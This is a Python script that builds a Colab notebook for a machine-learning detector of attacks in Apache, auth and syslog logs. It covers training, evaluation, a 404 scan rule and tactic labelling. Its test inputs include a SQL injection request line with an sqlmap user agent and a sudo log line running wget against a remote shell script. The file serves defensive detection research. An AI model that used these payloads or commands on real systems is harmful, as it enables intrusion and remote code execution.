"""Generate notebooks/Hybrid_Analyzer.ipynb (Google Colab or local Jupyter).

Every step shows its inputs, settings and outputs, so the notebook can be presented and questioned
without opening the source files.
"""
import json
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]

CELLS = [
    ("markdown", """# Security Log Analyzer: Hybrid v2
Detects attacks in **Apache web access logs**, **Linux auth logs** and **Linux syslog** with machine learning.

| Part | What it is |
|---|---|
| Supervised model | Extra Trees (picked from Random Forest / Extra Trees / XGBoost); learns from labelled attacks |
| Scan rule | 10+ HTTP 404 responses from one IP within 60 s → directory scan |
| Tactic model | Second Extra Trees that names the MITRE ATT&CK tactic (attack stage) |
| Tried and removed | Isolation Forest anomaly detector (section 7 shows why) |

**Colab:** Runtime type CPU. Run cell 1 and upload `Hybrid_Analyzer_Package.zip`, then run the cells top to bottom (about 5-10 minutes).
Every model is retrained here, so nothing depends on saved files."""),

    ("markdown", "## 1. Setup\nFinds the project (or asks for the ZIP), keeps Colab's NumPy/SciPy, installs anything missing, defines a small table printer."),
    ("code", """from pathlib import Path
import os, sys, zipfile, json

candidates = [Path.cwd(), Path.cwd() / 'ml-hybrid', Path('/content/security_log_analyzer/ml-hybrid'),
              Path(r'E:/CodexData/Workspaces/SecurityLogAnalyzer/ml-hybrid')]
ROOT = next((p for p in candidates if (p / 'project.json').exists() and (p / 'src/hybrid.py').exists()), None)
if ROOT is None:
    from google.colab import files
    uploaded = files.upload()
    archive_path = next(Path(name) for name in uploaded if name.lower().endswith('.zip'))
    destination = Path('/content/security_log_analyzer')
    destination.mkdir(exist_ok=True)
    with zipfile.ZipFile(archive_path) as archive:
        archive.extractall(destination)
    ROOT = destination / 'ml-hybrid'
ROOT = ROOT.resolve()
os.chdir(ROOT)
sys.path.insert(0, str(ROOT))
import bootstrap
from notebook_setup import prepare_environment
prepare_environment(ROOT)

def table(rows, headers):
    \"\"\"Print a list of rows as an aligned text table.\"\"\"
    rows = [[f'{v:.3f}' if isinstance(v, float) else str(v) for v in row] for row in rows]
    widths = [max(len(str(h)), *(len(r[i]) for r in rows)) for i, h in enumerate(headers)]
    print('  '.join(str(h).ljust(w) for h, w in zip(headers, widths)))
    print('  '.join('-' * w for w in widths))
    for r in rows:
        print('  '.join(v.ljust(w) for v, w in zip(r, widths)))

print('Project ready:', ROOT)"""),

    ("markdown", """## 2. The data
Three public datasets from Zenodo (open research data):

| Dataset | What it contains |
|---|---|
| CAM-LDS (18861762) | Scripted multi-step attacks on a lab network: auth, syslog, a little web |
| AIT-LDS v2.1 (19483937) | Simulated company network with attacks: auth logs |
| Organization X (20001206) | Web server logs labelled with the publisher's attack rules |

Logs are split by **capture** (one whole recording session) into train / validation / test, so the model is always
tested on sessions it has never seen. Attack and background rows are balanced per log type."""),
    ("code", """import collections
from src.pipeline import load_groups
from src.features import FAMILIES

groups, audit, manifest = load_groups(ROOT)

rows = []
for family in FAMILIES:
    for split in ('train', 'validation', 'test'):
        counts = [0, 0]
        captures = set()
        for g in groups:
            if g['log_type'] == family and g['split'] == split:
                counts[0] += g['counts'][0]; counts[1] += g['counts'][1]
                captures.update(g['capture_counts'])
        rows.append([family, split, len(captures), counts[1], counts[0]])
table(rows, ['log type', 'split', 'captures', 'attack lines', 'normal lines'])"""),
    ("markdown", "### 2.1 What the raw lines look like\nTwo attack and two normal examples per log type, with their reference label (the ground truth from the dataset)."),
    ("code", """shown = collections.Counter()
for g in groups:
    for slot, example in g['examples'].items():
        target = int(slot[0])
        key = (g['log_type'], target)
        if shown[key] >= 2:
            continue
        shown[key] += 1
        row = example['row']
        label = ', '.join(row['reference_labels']) if target else 'normal'
        print(f"[{g['log_type']} | {row['dataset']} | {label}]")
        print('   ', row['raw_line'][:170])"""),
    ("markdown", """**Worth noticing:** some Linux lines labelled as attacks look harmless (e.g. `systemd-logind: Watching system buttons`
appears both as normal and as attack T1547). The Linux datasets label every line produced *during an attack step*,
not only the malicious line itself. This label noise is the main limit on Linux accuracy."""),

    ("markdown", """## 3. From a log line to numbers
**Step 1 - parse:** each line is split into fields (time, IP, user, URL, service, message...).
**Step 2 - features:** the fields become 281 numbers the model can learn from."""),
    ("code", """from src.normalizer import parse_line

line = '192.0.2.10 - - [23/Mar/2021:10:30:00 +0000] "GET /product.php?id=1%27%20OR%201=1-- HTTP/1.1" 200 450 "-" "sqlmap/1.7"'
event = parse_line(line)
print('log type :', event['log_type'])
print('source ip:', event['source_ip'])
print('time     :', event['timestamp_utc'])
print('details  :', json.dumps(event['details'], indent=2))"""),
    ("code", """from src.features import (FEATURE_NAMES, HTTP_FEATURES, PAYLOAD_FEATURES, COMMON_FEATURES, LINUX_FEATURES,
                          AUTH_CONTEXT_FEATURES, HTTP_HASH_FEATURES, LINUX_HASH_FEATURES, RESPONSE_FEATURES, extract_features)

table([
    ['HTTP request shape', len(HTTP_FEATURES), 'path length, depth, query size, method, ../ count, digits...'],
    ['Payload (attack markers)', len(PAYLOAD_FEATURES), 'quotes, SQL keywords, OR 1=1, ../, /etc/passwd, <script>, shell commands...'],
    ['Common', len(COMMON_FEATURES), 'log type, outcome (Linux only), has IP / user, user is root'],
    ['Linux message', len(LINUX_FEATURES), 'service (sshd, sudo, cron...), event type, keywords, command details'],
    ['Auth history', len(AUTH_CONTEXT_FEATURES), 'events / failures from same IP or user in previous 5 and 30 minutes'],
    ['Hashed URL words', len(HTTP_HASH_FEATURES), 'words in the URL counted into 64 buckets'],
    ['Hashed message words', len(LINUX_HASH_FEATURES), 'words in the Linux message counted into 128 buckets'],
    ['TOTAL', len(FEATURE_NAMES), ''],
], ['group', 'count', 'examples'])
print('\\nNever given to any model (section 6 shows why):', RESPONSE_FEATURES)

features = extract_features(event)
print('\\nPayload features that fired for the SQL injection line above:')
table([[name, round(features[name], 3)] for name in PAYLOAD_FEATURES if features[name]], ['feature', 'value'])"""),

    ("markdown", """## 4. The three models and their settings
All three are **ensembles of decision trees**: many small trees each vote "attack" or "normal"; the final score is the
average vote (0 to 1). They differ in how the trees are built:

| Model | How trees are built |
|---|---|
| Random Forest | each tree trained on a random resample of the data; best split chosen from a random subset of features |
| Extra Trees | like Random Forest but split points are picked at random (more randomness, less overfitting) |
| XGBoost | trees built one after another, each one correcting the previous trees' mistakes (gradient boosting) |

**Settings explained:** `n_estimators` = number of trees; `max_features='sqrt'` = each split looks at about 16 of the
features; `min_samples_leaf=2` = a leaf needs at least 2 samples (prevents memorising single lines);
`max_depth` / `learning_rate` / `subsample` / `colsample_bytree` control how big and how cautious each XGBoost tree is;
`random_state=42` makes runs reproducible; `excluded` = features hidden from the model."""),
    ("code", """import train

for name, spec in train.candidate_models().items():
    print(spec['label'])
    for key, value in spec['parameters'].items():
        print(f'    {key:<18} {value}')

print('\\nDecision thresholds tried on validation data (one per log type):', train.THRESHOLD_GRID)
print('Training rows are weighted so each log type counts equally (otherwise syslog, the biggest, would dominate).')"""),
    ("markdown", """## 5. Train and compare
Each model is trained on the **train** captures. For each log type the threshold with the best F1 on **validation**
is chosen, and the model with the best validation macro F1 wins. The **test** captures are only used to report results.

*Precision* = of the lines flagged, how many were attacks. *Recall* = of the attacks, how many were flagged.
*F1* = balance of the two. *Macro F1* = average F1 over the three log types."""),
    ("code", """report = train.run(ROOT)

rows = []
for m in report['model_comparison']:
    for family, r in m['test'].items():
        tn, fp, fn, tp = (v for row in r['confusion_matrix'] for v in row)
        rows.append([m['label'], family, m['validation_thresholds'][family], r['attack_precision'], r['attack_recall'],
                     r['attack_f1'], f'TP {tp} FP {fp} FN {fn} TN {tn}'])
print('\\nHELD-OUT TEST RESULTS')
table(rows, ['model', 'log type', 'threshold', 'precision', 'recall', 'F1', 'confusion matrix'])
print()
table([[m['label'], m['validation_macro_f1'], m['test_macro_f1'], m['fit_seconds']] for m in report['model_comparison']],
      ['model', 'validation macro F1', 'test macro F1', 'train seconds'])"""),
    ("markdown", "### 5.1 What the selected model relies on\nFeature importance = how much each feature helped the trees split attacks from normal lines."),
    ("code", """table([[i['feature'], i['importance']] for i in report['feature_importance'][:15]], ['feature', 'importance'])"""),
    ("markdown", """### 5.2 Is one model actually better? (about 2-5 minutes)
A small gap in F1 can be luck. Three checks:
* **Bootstrap**: resample the test set 2000 times and see how often the ranking holds. Done per *record* and per
  *capture*; records from one capture are similar, so the capture version is the honest one.
* **McNemar test**: on the lines where exactly one model is right, is it always the same model?
* **Grouped cross-validation**: 5 folds x 5 repeats over all captures, compared with the Nadeau-Bengio corrected t-test.

Read the **p-value**: below 0.05 means the difference is unlikely to be luck. CI = 95% confidence interval."""),
    ("code", """import significance
significance.main()"""),

    ("markdown", """## 6. The 404 shortcut (key finding)
The first version of this model scored 93% but had learned **"HTTP 404 response = attack"**: in this data, attackers
mostly request pages that do not exist. Below, two Extra Trees models are trained live - one that can see the
response status/size and one that cannot - and the same request is scored with only the response changed."""),
    ("code", """import numpy as np
from sklearn.ensemble import ExtraTreesClassifier
from src.models import FeatureSubset
from src.pipeline import grouped_arrays

train_x, train_y, train_w, _ = grouped_arrays(groups, 'train')
def extra_trees(excluded):
    model = FeatureSubset(ExtraTreesClassifier(n_estimators=300, max_features='sqrt', min_samples_leaf=2, random_state=42, n_jobs=-1), excluded)
    return model.fit(train_x, train_y, sample_weight=train.equal_family_weights(train_x, train_w))

sees_status = extra_trees(())
final_model = extra_trees(tuple(RESPONSE_FEATURES))

rows = []
for path in ['/about.html', '/images/logo.gif', '/product.php?id=1%27%20OR%201=1--']:
    for status, size in ((200, 3400), (404, 656)):
        line = f'192.0.2.10 - - [23/Mar/2021:10:30:00 +0000] "GET {path} HTTP/1.1" {status} {size} "-" "Mozilla/5.0"'
        x = np.array([[extract_features(parse_line(line))[n] for n in FEATURE_NAMES]])
        rows.append([path, status, sees_status.predict_proba(x)[0, 1], final_model.predict_proba(x)[0, 1]])
table(rows, ['request', 'status', 'score: model sees status', 'score: final model'])
print('\\nA score of 0.65 or more is flagged as an attack for web logs.')"""),
    ("markdown", """For the *same* request, the model that sees the status jumps by about +0.3 just because the server answered 404,
while the final model gives the same score every time. The original v1 model (no payload features, status visible)
was worse: `/about.html` went from 0.20 with a 200 to 0.88 with a 404, and the SQL injection with a 200 scored only 0.33."""),
    ("markdown", """### 6.1 Measuring it on the whole test set (ablation)
Same model, three feature sets. **Flip rate** = share of test web requests whose verdict changes when only the
response is swapped between 200 and 404. The final model has 0% because it judges the request itself.
Its lower web test F1 comes from 120 directory-scan lines (e.g. `GET /backup`): one such request looks exactly like a
normal missing page, so the per-line model cannot see it; the scan rule handles those."""),
    ("code", """import ablation
ablation.main()"""),

    ("markdown", """## 7. Final detector and its experiments
This cell trains the final detector and runs every experiment behind it:
* **Two threshold modes**, both chosen on validation: *balanced* (best F1, the default) and *sensitive* (lowest
  Linux threshold whose validation precision is still >= 0.90) for teams that fear missed attacks more than noise.
  Web keeps its balanced threshold: with the scan rule it already misses only 1%.
* **Attack-step recall**: an attack step (one technique in one capture) counts as detected if at least one of its
  lines raises an alert - that is the unit an analyst actually investigates.
* **Isolation Forest experiment** (one per log type, trained on **normal lines only**; unusual lines are isolated by
  fewer random splits and score higher; threshold = 99th percentile of normal validation scores). It was measured and
  then **removed** from the final detector.
* **Leave-one-tactic-out** imitates a never-seen attack: one attack stage is hidden from training.
* **Tactic model** = a second Extra Trees (300 trees, balanced class weights) trained on attack lines only, predicting
  one of 11 MITRE ATT&CK tactics. Labels are mapped with `src/tactics.py`."""),
    ("code", """import train_hybrid
print('Sensitive mode: minimum validation precision', train_hybrid.SENSITIVE_MIN_PRECISION)
print('Isolation Forest experiment: n_estimators=300, max_samples=256 per tree, threshold quantile', train_hybrid.ANOMALY_QUANTILE)
print('Tactic model: tactics with fewer than', train_hybrid.MIN_TACTIC_TRAIN_RECORDS, 'training lines are merged into Other\\n')
hybrid_report = train_hybrid.run(ROOT)"""),
    ("markdown", """### 7.1 Missed attacks (false negative rate)
**FNR** = share of real attacks the model did not flag (1 - recall). Line level counts every log line; step level
counts attack steps with no alert at all. Most missed Linux lines are boot messages (`systemd: Started ...`) written
during a *reboot* attack step - the same lines appear as normal elsewhere, so no per-line model should flag them, and
adding a "machine just rebooted" feature would teach the model "reboot = attack" (another shortcut)."""),
    ("code", """points = hybrid_report['operating_points']
rows = []
for mode in ('balanced', 'sensitive'):
    for family, r in points[mode].items():
        rows.append([mode, family, r['threshold'], r['precision'], r['recall'], r['false_negative_rate'], r['false_positive_rate']])
table(rows, ['mode', 'log type', 'threshold', 'precision', 'recall', 'FNR', 'FPR'])
print('\\n(web lines here are the per-line model only; directory scans are caught by the rule, see 7.2)\\n')
for family, s in hybrid_report['attack_steps']['balanced'].items():
    print(f"{family}: {s['detected']}/{s['steps']} held-out attack steps raised at least one alert")"""),
    ("markdown", "### 7.1b Why Isolation Forest was removed"),
    ("code", """experiment = hybrid_report['isolation_forest_experiment']['held_out']
table([[family, experiment[family]['supervised_only']['recall'], experiment[family]['hybrid']['recall'],
        experiment[family]['supervised_only']['false_positive_rate'], experiment[family]['hybrid']['false_positive_rate']]
       for family in FAMILIES], ['log type', 'recall without IF', 'recall with IF', 'FPR without IF', 'FPR with IF'])
print('\\nIt catches a handful more attacks but raises many more false alarms; on top of model + scan rule it adds no web recall.')"""),
    ("markdown", """### 7.2 The full web system (answers "why is web recall only 0.37?")
All 120 directory-scan lines (`GET /backup`, `GET /admin`...) are in the **test** days only - the model never saw a
single scan in training, and one scan line looks exactly like a normal missing page. The 404-burst rule catches them.
Here the rule is replayed over the **real surrounding traffic** of each test day (about 14,000 requests on the scan day),
and the labelled test lines are scored for each combination."""),
    ("code", """s = hybrid_report['web_system']
print(f"held-out web test: {s['test_lines']} lines, {s['test_attacks']} attacks\\n")
table([[label, s[key]['precision'], s[key]['recall'], s[key]['f1'], s[key]['false_alarms']]
       for key, label in (('model_only', 'model only'), ('rule_only', 'scan rule only'),
                          ('model_plus_rule', 'model + scan rule'), ('model_rule_anomaly', 'model + rule + Isolation Forest'))],
      ['setup', 'precision', 'recall', 'F1', 'false alarms'])
print(f"\\nThe rule fired on {s['traffic_lines_flagged_by_rule']:,} of {s['traffic_lines']:,} web lines across all days.")"""),
    ("markdown", """### 7.3 Full days of real traffic (why the 99.5% precision needs a caveat)
The test sample above is **balanced** (half attack, half normal), which makes precision look higher than on a real
server, where attacks are rare. The dataset labels every line of the two held-out web days, so here every line of
those days is scored. Flags on lines the dataset calls normal are sorted by what they contain."""),
    ("code", """import full_day
fd = full_day.run(ROOT)
print()
for kind, lines in fd['unlabelled_flags']['examples'].items():
    print(kind.upper())
    for line in lines[:4]:
        print('   ', line[:150])"""),
    ("markdown", "### 7.4 Tactic model: per-tactic results on test\nAccuracy is compared with a baseline that always guesses the most common tactic for the log type."),
    ("code", """t = hybrid_report['tactic']['test']
print(f"accuracy {t['accuracy']:.3f} (baseline {t['baseline_family_majority_accuracy']:.3f})   macro F1 {t['macro_f1_present_classes']:.3f}\\n")
table([[c, t['support'][c], t['per_class_f1'][c]] for c in sorted(t['support'], key=lambda c: -t['support'][c])],
      ['tactic', 'test lines', 'F1'])
print('\\nConfusion matrix (rows = true tactic, columns = predicted), abbreviated names:')
labels = t['confusion_labels']
short = [''.join(word[0] for word in label.split()) for label in labels]
table([[short[i]] + row for i, row in enumerate(t['confusion_matrix'])], ['true\\\\pred'] + short)
print('\\n' + ', '.join(f'{s} = {l}' for s, l in zip(short, labels)))"""),

    ("markdown", """## 8. How one line is judged, step by step
1. Extra Trees score >= threshold for its log type → **ATTACK**
2. otherwise part of a 404 burst from one IP (needs the surrounding lines, so only when scanning whole files) → **SCAN**
3. otherwise → **ok**
Flagged lines get the tactic with the highest vote from the tactic model. Change `line` and re-run to test anything."""),
    ("code", """import joblib

bundle = joblib.load(ROOT / 'artifacts/hybrid_model.joblib')
line = 'Mar 23 10:41:00 server sudo:     root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.9/x.sh'

event = parse_line(line)
family = event['log_type']
x = np.array([[extract_features(event)[n] for n in FEATURE_NAMES]])
supervised = bundle['supervised']['model']
trees = supervised.estimator_.estimators_
votes = sum(tree.predict_proba(x[:, supervised.columns_])[0, 1] > 0.5 for tree in trees)
score = supervised.predict_proba(x)[0, 1]
balanced = bundle['supervised']['thresholds'][family]
sensitive = bundle['supervised']['sensitive_thresholds'][family]

print('line      :', line)
print('log type  :', family)
print(f'votes     : {votes}/{len(trees)} trees vote attack, average score {score:.3f}')
print(f'balanced  : threshold {balanced} ->', 'ATTACK' if score >= balanced else 'ok')
print(f'sensitive : threshold {sensitive} ->', 'ATTACK' if score >= sensitive else 'ok')
probabilities = bundle['tactic']['model'].predict_proba(x)[0]
top = np.argsort(probabilities)[::-1][:3]
print('tactic    :', ', '.join(f"{bundle['tactic']['model'].classes_[i]} {probabilities[i]:.0%}" for i in top))"""),

    ("markdown", "## 9. Scan the sample logs\nThe same tool as `analyze.py` on the command line. ATTACK / SCAN / ok, with score and tactic. Add `'--sensitive'` to the list for the low-threshold mode."),
    ("code", """import analyze
analyze.main(['samples/access.log', 'samples/auth.log', '--all'])"""),
    ("markdown", "## 10. Scan your own logs\nUpload Apache access logs, `auth.log` or `syslog` files. Results are also saved as JSON and downloaded."),
    ("code", """from google.colab import files
uploaded = files.upload()
folder = Path('/content/my_logs')
folder.mkdir(exist_ok=True)
paths = []
for name, content in uploaded.items():
    (folder / name).write_bytes(content)
    paths.append(str(folder / name))
analyze.main(paths + ['--json', str(folder / 'results.json')])
files.download(str(folder / 'results.json'))"""),
]


def lines(text):
    parts = text.split("\n")
    return [part + "\n" for part in parts[:-1]] + [parts[-1]]


def build():
    cells = []
    for index, (kind, text) in enumerate(CELLS):
        cell = {"cell_type": kind, "id": f"hybrid-{index:02d}", "metadata": {}, "source": lines(text)}
        if kind == "code":
            cell.update(execution_count=None, outputs=[])
        cells.append(cell)
    notebook = {
        "cells": cells,
        "metadata": {"kernelspec": {"display_name": "Python 3", "language": "python", "name": "python3"},
                     "language_info": {"name": "python"}, "colab": {"provenance": []}},
        "nbformat": 4, "nbformat_minor": 5,
    }
    path = ROOT / "notebooks" / "Hybrid_Analyzer.ipynb"
    path.write_text(json.dumps(notebook, indent=1), encoding="utf-8")
    return path


if __name__ == "__main__":
    print("Written", build())
